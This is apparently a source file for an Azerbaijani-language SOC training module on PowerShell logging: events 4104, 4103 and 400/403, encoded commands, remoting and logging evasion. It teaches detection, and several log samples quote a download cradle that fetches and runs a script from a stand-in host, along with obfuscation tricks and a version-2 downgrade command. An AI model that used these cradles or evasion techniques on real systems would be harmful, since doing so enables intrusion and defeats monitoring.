"""Windows Event Logs, module 6: PowerShell Logging (4103, 4104, 400/403, WinRM 6, encoded commands, download cradles and
obfuscation, remoting, downgrade and logging evasion). Detection-oriented: code is shown as it appears in the logs and is
explained only as far as needed to recognise it; nothing is meant to be run."""
from __future__ import annotations

from app.training.tracks.build import L, Q, S, T, X
from app.training.tracks.engine import Soc, TrackModule
from app.training.tracks.windows.ws_fin_07_powershell import WS_FIN_07_POWERSHELL

# ---------------------------------------------------------------- 1. Overview

OVERVIEW = L(
    "ps-logging-overview", "PowerShell hansı loglara yazır?",
    "PowerShell həm admin, həm də hücumçu üçün əsas alətdir. Onun fəaliyyəti bir neçə yerdə qalır: klassik \"Windows PowerShell\" logu (400/403 — mühərrik başladı/dayandı, command line ilə), PowerShell/Operational (4104 — icra olunan kodun mətni, 4103 — əmrlər və parametr dəyərləri), transcript faylları və remoting üçün WinRM/Operational.",
    [
        S("Log mənbələri",
          "Windows PowerShell 5.1 üçün əsas mənbələr:",
          "PowerShell-i danışan işçi kimi təsəvvür edin: qapı jurnalı onun binaya girib-çıxdığını (400/403), diktofon dediyi hər sözü (4104), protokol isə hər tapşırığı və detallarını (4103) yazır.",
          table=[["Log", "Event ID", "Nə yazır", "Necə açılır"],
                 ["Windows PowerShell", "400 / 403", "Mühərrik başladı / dayandı; HostApplication = command line, EngineVersion", "Həmişə"],
                 ["Windows PowerShell", "600, 800", "Provider-lər; pipeline detalları", "Həmişə / Module Logging"],
                 ["PowerShell/Operational", "4104", "Script block mətni (kod)", "Script Block Logging (və ya avtomatik Warning)"],
                 ["PowerShell/Operational", "4103", "Əmr + parametr dəyərləri", "Module Logging"],
                 ["PowerShell/Operational", "40961 / 40962", "Konsol başladı / hazırdır", "Həmişə"],
                 ["WinRM/Operational", "6, 91, 142 ...", "Remoting sessiyaları", "Həmişə"],
                 ["Transcript faylları", "—", "Konsolun giriş/çıxışı (mətn faylı)", "Transcription siyasəti"]]),
        S("Versiyalar: 2.0, 5.1 və 7",
          "• Windows PowerShell 5.1 (powershell.exe): Windows-un daxili versiyası, bütün yuxarıdakı loglar.\n"
          "• PowerShell 7 (pwsh.exe): ayrıca quraşdırılır, ayrıca log yazır: PowerShellCore/Operational. Siyasətlər də ayrıca ola bilər.\n"
          "• Windows PowerShell 2.0: köhnə mühərrik, script block və module logging YOXDUR. Hücumçular onu loglardan yayınmaq üçün işə salır (downgrade). 400-də EngineVersion=2.0 görünür.\n"
          "SOC qaydası: logları yoxlayarkən hansı versiyanın işlədiyinə baxın; pwsh.exe istifadə olunursa PowerShellCore/Operational logunu da toplayın.",
          "Eyni işçinin üç fərqli vəsiqəsi: yeni vəsiqə (5.1) hər yerdə qeyd olunur, ayrıca şöbənin vəsiqəsi (7) başqa jurnala yazılır, köhnə vəsiqə (2.0) isə heç yerdə qeyd olunmur.",
          note="WS-FIN-07-də 10:06:58-də EngineVersion=2.0 ilə 400 var, amma həmin vaxtda heç bir 4104 yoxdur. Bu, downgrade-in klassik izidir.", kind="soc"),
        S("Bu modulda: WS-FIN-07, 08:30–10:10",
          "W1-də Script Block Logging artıq açıq idi (4104-də yükləmə skripti). 08:59-da command line ilə eyni GPO (CHG-4421) Module Logging-i də açdı: 4103 hadisələri yalnız bundan sonra var.\n"
          "W5-in vaxt aralığından sonra, 10:06–10:09-da implant yenidən PowerShell işə salır. Bu dəfə proses loglarında yox, PowerShell loglarında nə etdiyini oxuyacaqsınız.",
          "Diktofon səhərdən işləyirdi; saat 13:00-dan (yerli vaxt) protokolçu da işə başladı.",
          note="Simulyatorda üç log var: PowerShell/Operational, Windows PowerShell və WinRM/Operational. Log seçicisindən dəyişin.", kind="tip"),
    ],
    [
        Q("q1", "PowerShell kodunun mətnini hansı hadisə yazır?", ["400", "4103", "4104", "40961"], 2,
          "4104 Script Block Logging-dir: icra olunan kodun mətni."),
        Q("q2", "400 hadisəsinin SOC üçün ən dəyərli sahəsi hansıdır?", ["SequenceNumber", "HostApplication (command line) və EngineVersion", "HostName", "RunspaceId"], 1,
          "HostApplication prosesin command line-ıdır; EngineVersion downgrade-i göstərir."),
        Q("q3", "pwsh.exe (PowerShell 7) hadisələri harada axtarılmalıdır?", ["Windows PowerShell", "PowerShellCore/Operational", "Security", "Heç yerdə"], 1,
          "PowerShell 7 ayrıca PowerShellCore/Operational loguna yazır."),
        Q("q4", "Niyə hücumçu PowerShell 2.0-ı işə salmaq istəyə bilər?",
          ["Daha sürətlidir", "2.0-da script block və module logging yoxdur", "2.0 admin hüququ verir", "2.0 şəbəkəni gizlədir"], 1,
          "Downgrade logging-dən yayınmaq üçündür (T1562.010)."),
    ],
)

# ---------------------------------------------------------------- 2. 4104

E4104 = L(
    "script-block-4104", "4104: Script Block Logging",
    "4104 PowerShell-in icra etmək üçün kompilyasiya etdiyi hər kod blokunun mətnini yazır: skript faylları, -Command mətni, Invoke-Expression ilə icra olunan sətirlər, funksiyalar. Kod diskə heç vaxt yazılmasa belə (yaddaşdan icra), 4104-də görünür.",
    [
        S("Sahələr",
          "4104-ün əsas sahələri:",
          "Diktofon yazısı: nə deyildi (ScriptBlockText), hansı vərəqdən oxundu (Path), uzun nitq neçə hissəyə bölündü (MessageNumber/Total).",
          table=[["Sahə", "Mənası"],
                 ["ScriptBlockText", "Kodun mətni"],
                 ["ScriptBlockId", "Blokun unikal ID-si; böyük bloklar bir neçə 4104-ə bölünür"],
                 ["MessageNumber / MessageTotal", "\"Creating Scriptblock text (2 of 5)\": hissələri ID ilə birləşdirin"],
                 ["Path", "Skript faylının yolu; boşdursa kod komanda sətrindən, IEX-dən və ya interaktiv gəlib"],
                 ["Level", "Warning (3): Windows mətndə şübhəli sözlər tapıb; Verbose (5): adi blok"],
                 ["User (System bölməsi)", "Kodu icra edən hesab"]]),
        S("Avtomatik Warning",
          "Script Block Logging söndürülü olsa belə, PowerShell 5 şübhəli sözlər (məs. Net.WebClient, DownloadString, Add-Type, VirtualAlloc, IEX-ə yaxın nümunələr) olan blokları Warning səviyyəsində yazır.\n"
          "Bu faydalıdır, amma:\n"
          "• Warning \"zərərli\" demək deyil: admin skriptləri də bu sözləri istifadə edir.\n"
          "• Verbose \"zərərsiz\" demək deyil: WS-FIN-07-də r.ps1-in mətni (svc_backup parolu, remoting, Finance arxivi) Verbose kimi yazılıb, çünki orada açar sözlər yoxdur.\n"
          "Tam görünürlük üçün Script Block Logging bütün bloklar üçün açılmalıdır.",
          "Diktofon yalnız \"seyf\", \"açar\" sözlərini eşidəndə qırmızı işıq yandırır. Oğru bu sözləri işlətmədən də plan danışa bilər.",
          note="Hadisələri Level-ə görə filtrləyib yalnız Warning-lərə baxmaq yayılmış səhvdir.", kind="warn"),
        S("Qatlar: IEX və 4104",
          "Kod başqa kodu icra edəndə (Invoke-Expression, [ScriptBlock]::Create, -EncodedCommand), hər qat ayrıca 4104 yaradır:\n"
          "1. Komanda sətrindəki kod: IEX (New-Object Net.WebClient).DownloadString('...') → 4104 (Warning).\n"
          "2. Yüklənən və IEX ilə icra olunan skript (r.ps1) → ayrıca 4104, Path boş.\n"
          "Bu, \"fileless\" hücumların əsas izidir: skript diskdə yoxdur, amma onun mətni logdadır. Qatları vaxt və eyni proses (System → Execution ProcessID) ilə əlaqələndirin.",
          "Məktubun içindən başqa məktub çıxır: diktofon hər ikisini ayrıca oxuyur.",
          code="10:07:05.512  4104 (Warning)  IEX (New-Object Net.WebClient).DownloadString('ht'+'tp://...r.ps1')\n10:07:06.218  4104 (Verbose)  $pw = ConvertTo-SecureString ... Invoke-Command -ComputerName SRV-FS-01 ..."),
    ],
    [
        Q("q1", "4104-də Path boşdur. Bu nə deməkdir?",
          ["Skript silinib", "Kod fayldan yox, komanda sətrindən, interaktiv və ya IEX ilə gəlib", "Log korlanıb", "Kod icra olunmayıb"], 1,
          "Path yalnız skript faylından icra zamanı doldurulur.",
          context="Creating Scriptblock text (1 of 1):\n$pw = ConvertTo-SecureString '...' -AsPlainText -Force\n...\n\nScriptBlock ID: 6f1c...\nPath: "),
        Q("q2", "\"Creating Scriptblock text (2 of 4)\" nə deməkdir?",
          ["İkinci cəhd", "Böyük blok 4 hissəyə bölünüb; ScriptBlockId ilə birləşdirilməlidir", "4 skript icra olunub", "Xəta"], 1,
          "Uzun bloklar bir neçə 4104-ə bölünür; hamısını eyni ScriptBlockId ilə yığın."),
        Q("q3", "Hansı fikir doğrudur?",
          ["Warning səviyyəli 4104 həmişə zərərlidir", "Verbose səviyyəli 4104 həmişə zərərsizdir", "Level yalnız açar sözlərə əsaslanır; qərar məzmuna görə verilir", "4104 yalnız fayl skriptlərini yazır"], 2,
          "Avtomatik Warning açar söz siyahısıdır, hökm deyil."),
        Q("q4", "Yaddaşdan icra olunan (diskə yazılmayan) skriptin mətni harada görünə bilər?",
          ["Heç yerdə", "4104-də (Script Block Logging)", "Yalnız 4688-də", "Yalnız Prefetch-də"], 1,
          "4104 kodun kompilyasiya olunan mətnini yazır, mənbəyindən asılı olmayaraq."),
    ],
)

# ---------------------------------------------------------------- 3. 4103

E4103 = L(
    "module-4103", "4103: Module Logging və parametr dəyərləri",
    "4103 hər icra olunan əmri və ona verilən parametr dəyərlərini yazır. 4104 kodu necə yazıldığı kimi göstərir, 4103 isə icra anında dəyişənlərin real dəyərlərini: hansı URL, hansı kompüter, hansı fayl yolu.",
    [
        S("4103-ün quruluşu",
          "Mesajın iki hissəsi var:\n"
          "• Payload: CommandInvocation(əmr) və hər parametr üçün ParameterBinding(əmr): name=\"...\"; value=\"...\".\n"
          "• Context: Host Application (command line), Engine Version, Runspace ID, Pipeline ID, Command Name, Script Name, Sequence Number, User, Connected User (remoting-də uzaq istifadəçi).",
          "4104 tapşırığın mətnidir (\"$x ünvanına get\"), 4103 isə icra anında $x-in həqiqətən nə olduğunu göstərir.",
          code="CommandInvocation(Invoke-Command): \"Invoke-Command\"\nParameterBinding(Invoke-Command): name=\"ComputerName\"; value=\"SRV-FS-01.cdslab.example\"\nParameterBinding(Invoke-Command): name=\"Credential\"; value=\"System.Management.Automation.PSCredential\"\n\nContext:\n        Host Application = powershell.exe -NoP -NonI -W Hidden -c \"IEX ...\"\n        User = CDSLAB\\a.karimova"),
        S("4104 ilə 4103 birlikdə",
          "Obfuskasiya olunmuş kodda 4104 mətni oxumaq çətin ola bilər; 4103 isə nəticəni göstərir: məsələn, birləşdirilmiş sətirlərdən yaranan URL, deşifrə olunmuş fayl yolu.\n"
          "Məhdudiyyətlər:\n"
          "• 4103 yalnız cmdlet və funksiyalar üçündür; .NET metodları ((New-Object Net.WebClient).DownloadString) 4103 yaratmır — yalnız New-Object görünür.\n"
          "• Həcmi böyükdür; bəzi mühitlər yalnız seçilmiş modulları loglayır.\n"
          "• Parametr dəyərləri sirləri də yaza bilər (ConvertTo-SecureString -AsPlainText String=\"...\").",
          "Protokolçu yalnız rəsmi tapşırıqları yazır; işçinin telefonla etdiyi şəxsi danışığı (metod çağırışı) protokolda yoxdur.",
          note="WS-FIN-07-də 4103 ConvertTo-SecureString üçün svc_backup-ın parolunu açıq mətnlə yazıb: W5-dəki net use-dan sonra ikinci yer. Hər iki mənbədə girişi məhdudlaşdırın.", kind="warn"),
        S("Module Logging-i açmaq",
          "GPO: Administrative Templates → Windows Components → Windows PowerShell → \"Turn on Module Logging\", Module Names: * (bütün modullar).\n"
          "Registry: HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging\\EnableModuleLogging = 1 və ModuleNames altında *.\n"
          "Tövsiyə olunan minimum dəst (Microsoft və bir çox standartlara görə): Script Block Logging + Module Logging + Transcription (mərkəzi qovluğa) və PowerShell/Operational log ölçüsünün artırılması (standart 15 MB tez dolur).",
          "Protokolçunu işə götürmək və ona kifayət qədər dəftər vermək.",
          code="reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging\nreg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\nreg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\Transcription"),
    ],
    [
        Q("q1", "4103 hansı məlumatı verir ki, 4104 həmişə vermir?",
          ["Kodun mətni", "İcra anında parametrlərin real dəyərləri", "Faylın hash-i", "Prosesin anası"], 1,
          "4103 ParameterBinding-də real dəyərləri yazır."),
        Q("q2", "(New-Object Net.WebClient).DownloadString(...) üçün 4103-də nə görünəcək?",
          ["DownloadString üçün ayrıca 4103", "Yalnız New-Object (TypeName=Net.WebClient); metod çağırışı 4103 yaratmır", "Heç nə", "4688"], 1,
          "4103 cmdlet/funksiya səviyyəsindədir; .NET metodları görünmür.",
          context="4104: IEX (New-Object Net.WebClient).DownloadString('ht'+'tp://.../r.ps1')\n4103: CommandInvocation(New-Object): \"New-Object\"\n      ParameterBinding(New-Object): name=\"TypeName\"; value=\"Net.WebClient\""),
        Q("q3", "WS-FIN-07-də 4103 hadisələri niyə yalnız 08:59-dan sonra var?",
          ["Hücumçu onları silib", "Module Logging 08:59-da GPO ilə (CHG-4421) açılıb", "4103 yalnız SYSTEM üçündür", "Log dolub"], 1,
          "Siyasət açılmazdan əvvəl 4103 yazılmır."),
    ],
)

# ---------------------------------------------------------------- 4. Classic log

CLASSIC = L(
    "classic-400", "Klassik log: 400/403, HostApplication və downgrade",
    "\"Windows PowerShell\" logu köhnədir, amma çox dəyərlidir: hər PowerShell mühərrikinin başlaması (400) və dayanması (403) burada, command line (HostApplication) və versiya (EngineVersion) ilə yazılır — hətta 2.0 mühərrikində də.",
    [
        S("400 və 403",
          "400 \"Engine state is changed from None to Available\" — mühərrik başladı. 403 \"... from Available to Stopped\" — dayandı.\n"
          "Details hissəsində:\n"
          "• HostApplication: prosesin command line-ı (4688 command line siyasəti olmadan da görünür!).\n"
          "• EngineVersion: 5.1..., 2.0 (downgrade), 7.x.\n"
          "• HostName: ConsoleHost (powershell.exe), ServerRemoteHost (remoting-in server tərəfi), Default Host və ya başqa (PowerShell-i öz daxilində işlədən proqramlar).\n"
          "400 ilə 403 arasındakı vaxt PowerShell sessiyasının müddətidir.",
          "Qapı jurnalı: kim, hansı tapşırıq vərəqəsi ilə, hansı vəsiqə ilə girdi və nə vaxt çıxdı.",
          code="Engine state is changed from None to Available.\n\tHostName=ConsoleHost\n\tHostApplication=powershell.exe -Version 2 -NoP -NonI -W Hidden -c \"IEX ...\"\n\tEngineVersion=2.0"),
        S("Downgrade-in aşkarlanması",
          "Əlamətlər:\n"
          "• 400-də EngineVersion=2.0 (və ya HostApplication-da -Version 2 / -v 2).\n"
          "• Eyni vaxtda PowerShell/Operational-da 4104 və 4103 yoxdur.\n"
          "• Ardınca qısa müddətdə 5.1 sessiyası (alət 2.0-da işləməyəndə hücumçu yenidən cəhd edir).\n"
          "Qarşısının alınması: Windows PowerShell 2.0 komponentini silmək (Disable-WindowsOptionalFeature -FeatureName MicrosoftWindowsPowerShellV2Root). 2.0 .NET 2.0/3.5 tələb edir; onlar yoxdursa işə düşmür. Yeni Windows versiyalarında 2.0 artıq çıxarılır.",
          "Kamerasız köhnə qapı: onu bağlamaq lazımdır.",
          note="WS-FIN-07-də 2.0 sessiyası 0,6 saniyə işləyib və heç bir 4104 qoymayıb. O, nə etdi? 4104 olmadığı üçün log bunu deyə bilmir; şəbəkə loglarına (proxy, W7 Sysmon 3) baxmaq lazımdır.", kind="soc"),
        S("Transcription və digər mənbələr",
          "• Transcript faylları (Start-Transcript və ya \"Turn on PowerShell Transcription\" siyasəti): konsolun giriş və çıxışını mətn fayllarına yazır; çıxışı (nəticələri) görmək üçün yeganə daxili yoldur. Mərkəzi, yazma icazəsi məhdud qovluğa yönəldin.\n"
          "• PSReadLine tarixçəsi (%APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt): interaktiv yazılan əmrlər. Hücumçu silə bilər; avtomatlaşdırılmış (-c) əmrlər oraya düşmür.\n"
          "• 800 (Pipeline Execution Details): Module Logging açıq olanda klassik logda da əmr detalları.",
          "Diktofon sözləri, transcript isə həm sualı, həm də cavabı yazır."),
    ],
    [
        Q("q1", "4688-də command line yoxdur, amma PowerShell-in hansı parametrlərlə başladığını bilmək lazımdır. Harada baxmaq olar?",
          ["Heç yerdə", "Windows PowerShell 400 → HostApplication", "4689", "Security 4624"], 1,
          "400-ün HostApplication sahəsi command line-dır."),
        Q("q2", "400-də EngineVersion=2.0 və eyni vaxtda heç bir 4104 yoxdur. Nəticə?",
          ["Log xətası", "PowerShell 2.0 downgrade: script block logging-dən yayınma (T1562.010)", "Normal SCCM", "Windows yeniləməsi"], 1,
          "2.0 mühərriki 4104/4103 yazmır."),
        Q("q3", "Downgrade-in qarşısını almaq üçün ən effektiv tədbir hansıdır?",
          ["Log ölçüsünü artırmaq", "Windows PowerShell 2.0 komponentini silmək", "4689-u açmaq", "PowerShell 7 quraşdırmaq"], 1,
          "2.0 olmadıqda downgrade mümkün deyil."),
        Q("q4", "Bu iki hadisə nə deyir?",
          ["PowerShell 4 dəqiqə işləyib", "Sessiya ~4 dəqiqə (08:51:02–08:54:59) davam edib; HostApplication eyni prosesdir", "İki fərqli hücum", "403 xətadır"], 1,
          "400 və 403 eyni HostId/RunspaceId ilə sessiyanın başlanğıc və sonunu göstərir.",
          context="08:51:02.900  400  HostApplication=powershell.exe -NoP -W Hidden -EncodedCommand JABkACAAPQAg...\n08:54:59.012  403  HostApplication=powershell.exe -NoP -W Hidden -EncodedCommand JABkACAAPQAg..."),
    ],
)

# ---------------------------------------------------------------- 5. Encoded commands

ENCODED = L(
    "encoded-commands", "-EncodedCommand və PowerShell parametrləri",
    "-EncodedCommand (-enc, -e, -ec) PowerShell koduna base64 ilə ötürmək imkanı verir: dırnaq problemlərini həll edir, amma kodu insan gözündən gizlədir. Analitik onu təhlükəsiz şəkildə deşifrə edib oxumalıdır — heç vaxt icra etmədən.",
    [
        S("Tez-tez görünən parametrlər",
          "PowerShell parametrləri qısaldıla bilər: -NoProfile = -NoP = -nop, -WindowStyle Hidden = -W Hidden = -w h, -EncodedCommand = -enc = -e = -ec.",
          "Qısaltmalar: \"Gizli, profilsiz, interaktivsiz\" əmr — kiminsə görünməmək istəməsinin əlaməti.",
          table=[["Parametr", "Mənası", "Qiymətləndirmə"],
                 ["-NoProfile (-nop)", "Profil skriptlərini yükləmə", "Admin skriptlərində də var"],
                 ["-NonInteractive (-noni)", "İstifadəçidən soruşma", "Avtomatlaşdırma"],
                 ["-WindowStyle Hidden (-w hidden)", "Pəncərə gizli", "İstifadəçi kompüterində şübhəli"],
                 ["-ExecutionPolicy Bypass (-ep bypass)", "Execution policy-ni keç", "Çox yayılmış, tək başına zəif siqnal"],
                 ["-EncodedCommand (-enc, -e)", "Base64 (UTF-16LE) kod", "Deşifrə edib oxuyun"],
                 ["-Command (-c)", "Mətn kimi kod", "Kodu oxuyun"],
                 ["-Version 2 (-v 2)", "Köhnə mühərrik", "Downgrade"]]),
        S("Base64-ü təhlükəsiz deşifrə etmək",
          "-EncodedCommand UTF-16LE mətnin base64-üdür. Deşifrə nəticəsini yalnız MƏTN kimi oxuyun:",
          "Şifrəli məktubu açıb oxuyuruq, amma içindəki göstərişləri yerinə yetirmirik.",
          code="# Yalnız mətn çıxarır, heç nəyi icra etmir:\n$b64 = 'JABkACAAPQAgAEoAbwBpAG4ALQBQAGEAdABoAC...'\n[System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))\n\n# CyberChef: From Base64 → Decode text (UTF-16LE)",
          note="Deşifrə olunmuş kodu heç vaxt icra etməyin, IEX-ə və ya PowerShell pəncərəsinə \"yoxlamaq üçün\" yapışdırmayın. Analizi izolə olunmuş mühitdə, mətn redaktorunda edin.", kind="warn"),
        S("4104 deşifrəni sizin yerinizə edir",
          "Script Block Logging açıqdırsa, -EncodedCommand ilə ötürülən kod 4104-də artıq deşifrə olunmuş halda görünür: W1-də 08:51:05-dəki 4104 yükləmə skriptinin açıq mətnidir.\n"
          "Ona görə iş ardıcıllığı: 400/4688-də encoded command görürsünüz → eyni vaxt və prosesdə 4104-ü tapırsınız → mətni oxuyursunuz. Base64-ü əl ilə deşifrə etmək yalnız 4104 olmayanda (logging söndürülüb, 2.0, başqa host) lazımdır.\n"
          "Çox qatlı kodlaşdırma (base64 daxilində gzip, daxilində yenə base64) halında hər icra olunan qat ayrıca 4104 olur.",
          "Tərcüməçi artıq çevirib: orijinal şifrəni açmağa vaxt sərf etməyin, tərcüməni oxuyun."),
    ],
    [
        Q("q1", "-EncodedCommand hansı kodlaşdırmanı istifadə edir?", ["UTF-8 base64", "UTF-16LE (Unicode) mətnin base64-ü", "ROT13", "Hex"], 1,
          "Buna görə base64 mətnində tez-tez \"A\" hərfləri görünür (JABkACAAPQ...)."),
        Q("q2", "Encoded command-ı necə təhlükəsiz oxumaq olar?",
          ["powershell.exe -enc ... ilə işə salıb nəticəyə baxmaq", "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(...)) ilə yalnız mətnə çevirmək", "IEX ilə", "Faylı açmaq"], 1,
          "Kodu icra etmədən mətnə çevirin."),
        Q("q3", "Encoded command görürsünüz və Script Block Logging açıqdır. Ən sürətli addım?",
          ["Base64-ü əl ilə deşifrə etmək", "Eyni vaxtda və eyni prosesdə 4104-ü tapıb deşifrə olunmuş mətni oxumaq", "Kompüteri yenidən başlatmaq", "Heç nə"], 1,
          "4104 artıq açıq mətni saxlayır."),
        Q("q4", "Bu parametrlərdən hansı tək başına ən zəif siqnaldır?", ["-W Hidden (istifadəçi kompüterində)", "-ExecutionPolicy Bypass", "-Version 2", "-EncodedCommand"], 1,
          "Bypass bir çox qanuni idarəetmə alətində istifadə olunur (W5-dəki SCCM)."),
    ],
)

# ---------------------------------------------------------------- 6. Cradles and obfuscation

CRADLES = L(
    "cradles-obfuscation", "Download cradle-lar və obfuskasiya",
    "\"Download cradle\" uzaq serverdən kod yükləyib dərhal icra edən qısa PowerShell ifadəsidir. Obfuskasiya isə kodu açar sözlərə əsaslanan aşkarlamadan gizlətmək üçün dəyişdirməkdir. Hər ikisinin izləri 4104 və 4103-də qalır.",
    [
        S("Cradle nümunələri (aşkarlama üçün)",
          "Tez-tez görünən formalar və onların log izləri:",
          "Poçtla gələn bağlamanı açmadan dərhal işlətmək: yükləmə (download) və icra (IEX) bir sətirdə.",
          table=[["Forma", "4104-də görünən", "4103-də"],
                 ["IEX (New-Object Net.WebClient).DownloadString('URL')", "Bütün ifadə; Warning", "New-Object, Invoke-Expression"],
                 ["Invoke-WebRequest / iwr URL | iex", "Bütün ifadə", "Invoke-WebRequest (Uri dəyəri), Invoke-Expression"],
                 ["Invoke-RestMethod / irm URL | iex", "Bütün ifadə", "Invoke-RestMethod, Invoke-Expression"],
                 ["Start-BitsTransfer -Source URL", "Bütün ifadə", "Start-BitsTransfer"],
                 ["[ScriptBlock]::Create(...)", "Həm yaradan kod, həm də yaradılan blok", "—"]],
          note="Aşkarlamada iki hissəni birlikdə axtarın: yükləmə (WebClient, Invoke-WebRequest, Net.Http) və icra (IEX, Invoke-Expression, ScriptBlock::Create). İkisinin birlikdə olması qanuni skriptlərdə nadirdir.", kind="soc"),
        S("Obfuskasiya üsulları və 4104",
          "Tez-tez görünən üsullar (tanımaq üçün):\n"
          "• Sətir birləşdirmə: 'ht'+'tp://' — URL axtarışını yayındırır.\n"
          "• Format operatoru: '{1}{0}' -f 'String','Download'.\n"
          "• Backtick: I`E`X, Ne`w-Ob`ject.\n"
          "• Simvol kodları: [char]73+[char]69+[char]88.\n"
          "• Tərs sətirlər, base64 içində base64, gzip.\n"
          "• Böyük-kiçik hərf qarışığı: iNvOkE-eXpReSsIoN.\n"
          "Vacib: 4104 kodu yazıldığı kimi göstərir (obfuskasiya ilə), amma obfuskasiyanın arxasında icra olunan hər yeni blok (IEX ilə) açıq mətnlə ayrıca 4104 olur. 4103 isə parametr dəyərlərini artıq hesablanmış halda göstərir.",
          "Gizli dildə yazılmış məktub: diktofon gizli dili yazır, amma məktubu oxuyan şəxs onu ucadan açıq dildə təkrarlayanda o da yazılır.",
          code="4104 #1 (Warning): IEX (New-Object Net.WebClient).DownloadString('ht'+'tp://cdn-update-sync.example/s/r.ps1')\n4104 #2 (Verbose): $pw = ConvertTo-SecureString ...   <- r.ps1, açıq mətn"),
        S("AMSI",
          "AMSI (Antimalware Scan Interface) PowerShell-in icra etməzdən əvvəl kodu (obfuskasiya açıldıqdan sonra) antivirusa göstərməsidir. Defender bir bloku bloklayanda PowerShell xəta verir, Defender öz logunda (Microsoft-Windows-Windows Defender/Operational 1116/1117) qeyd yazır.\n"
          "Hücumçular AMSI-ni söndürməyə çalışır (T1562.001); bu cəhdlərin kodu da adətən 4104-də Warning kimi görünür (məs. AmsiUtils, amsiInitFailed sözləri). Belə 4104 tapmaq yüksək prioritetli alertdir.",
          "Kitabxanaçı kitabı oxucuya verməzdən əvvəl yoxlayır. Kimsə kitabxanaçını yayındırmağa çalışırsa, bu özü həyəcan siqnalıdır."),
    ],
    [
        Q("q1", "Hansı ifadə download cradle-dır?",
          ["Get-ChildItem C:\\Temp", "IEX (New-Object Net.WebClient).DownloadString('http://...')", "Get-Service Spooler", "Export-Clixml -Path hw.xml"], 1,
          "Uzaq kodu yükləyib dərhal icra edir."),
        Q("q2", "URL 'ht'+'tp://' kimi bölünüb. Bu hansı aşkarlamanı çətinləşdirir və nə kömək edir?",
          ["Heç nəyi; obfuskasiya deyil", "\"http://\" sətir axtarışını; amma yüklənən skript ayrıca 4104-də açıq mətnlə görünür", "4688-i silir", "AMSI-ni söndürür"], 1,
          "Obfuskasiya bir qatı gizlədir; icra olunan növbəti qat yenə loglanır."),
        Q("q3", "4104-də \"amsiInitFailed\" sözü olan blok. Nə etməli?",
          ["Görməzdən gəlmək", "Yüksək prioritetlə araşdırmaq: AMSI-ni söndürmə cəhdi (T1562.001)", "Defender-i yeniləmək kifayətdir", "Log səhvidir"], 1,
          "AMSI bypass cəhdi açıq zərərli niyyət əlamətidir."),
    ],
)

# ---------------------------------------------------------------- 7. Remoting

REMOTING = L(
    "ps-remoting", "PowerShell Remoting: client və server izləri",
    "PowerShell Remoting (Invoke-Command, Enter-PSSession) WinRM (TCP 5985/5986) üzərindən başqa kompüterdə kod icra edir. Adminlər üçün əsas alətdir; hücumçular üçün isə etibarlı hesabla lateral movement üsuludur (T1021.006). İzlər həm client, həm də server tərəfdə qalır.",
    [
        S("Client tərəfi (WS-FIN-07)",
          "• PowerShell/Operational 4104: Invoke-Command mətni (hədəf, -Credential, -ScriptBlock).\n"
          "• 4103: Invoke-Command ComputerName və Credential dəyərləri.\n"
          "• WinRM/Operational 6: \"Creating WSMan Session. The connection string is: SRV-FS-01.cdslab.example/wsman?PSVersion=5.1...\".\n"
          "• Security 4648 (explicit credentials): başqa hesabın parolu ilə qoşulma (Subject a.karimova, Account Whose Credentials Were Used: svc_backup).\n"
          "• Şəbəkə: 5985/TCP-yə əlaqə (Sysmon 3, firewall).",
          "Zəng edən tərəf: telefon kitabçasında kimə zəng edildiyi və kimin adından danışıldığı."),
        S("Server tərəfi (SRV-FS-01)",
          "• Security 4624 Logon Type 3, Authentication Package Kerberos/NTLM, hesab svc_backup, mənbə 10.20.30.47.\n"
          "• Proses: wsmprovhost.exe (svchost.exe → wsmprovhost.exe) — remoting sessiyasının host prosesi.\n"
          "• Windows PowerShell 400: HostName=ServerRemoteHost, HostApplication=C:\\Windows\\system32\\wsmprovhost.exe -Embedding.\n"
          "• PowerShell/Operational 4104: -ScriptBlock-un mətni (server tərəfdə icra olunan kod).\n"
          "• 4103: User = svc_backup, Connected User = mənbə hesab.\n"
          "• WinRM/Operational 91 (sessiya yaradıldı) və digərləri.",
          "Zəngi qəbul edən tərəf: kim zəng etdi, nə istədi və nə edildi.",
          table=[["Sual", "Client (WS-FIN-07)", "Server (SRV-FS-01)"],
                 ["Hədəf / mənbə", "WinRM 6, 4103 ComputerName", "4624 IpAddress"],
                 ["Hansı hesab?", "4103 Credential, 4648", "4624 TargetUserName"],
                 ["Hansı kod?", "4104 (bütün skript)", "4104 (yalnız ScriptBlock), 400 ServerRemoteHost"],
                 ["Nəticə", "—", "Fayl yaradılması (Sysmon 11), 5145"]]),
        S("Normal və şübhəli remoting",
          "Normal: admin jump host-dan (WS-IT-02) admin hesabı ilə serverlərə, dəyişiklik tiketi çərçivəsində; idarəetmə alətləri (SCCM, monitorinq).\n"
          "Şübhəli: istifadəçi iş stansiyasından serverə; servis hesabı ilə (svc_backup interaktiv iş üçün deyil); skriptdə açıq parol (ConvertTo-SecureString -AsPlainText); iş stansiyaları arasında remoting.\n"
          "Qarşısının alınması: WinRM-i yalnız admin şəbəkəsindən icazə vermək (firewall), JEA (Just Enough Administration) endpoint-ləri, servis hesablarına \"Deny log on\" hüquqları.",
          "Mühasibin kompüterindən server otağına uzaqdan əmr göndərilməsi, özü də ehtiyat nüsxə xidmətinin adı ilə."),
    ],
    [
        Q("q1", "Remoting-in server tərəfində hansı proses PowerShell kodunu icra edir?", ["powershell.exe", "wsmprovhost.exe", "winrm.cmd", "lsass.exe"], 1,
          "Remoting sessiyası wsmprovhost.exe daxilində işləyir; 400-də HostName=ServerRemoteHost."),
        Q("q2", "WinRM/Operational 6 nəyi göstərir?",
          ["Server tərəfdə sessiya yaradıldı", "Client tərəfdə hansı hədəfə WS-Man sessiyası yaradıldığını", "Parol dəyişikliyi", "Xidmətin dayanması"], 1,
          "Connection string hədəfi göstərir.",
          context="Microsoft-Windows-WinRM/Operational  Event ID 6\nCreating WSMan Session. The connection string is: SRV-FS-01.cdslab.example/wsman?PSVersion=5.1.22621.4391"),
        Q("q3", "Hansı remoting ən çox şübhəlidir?",
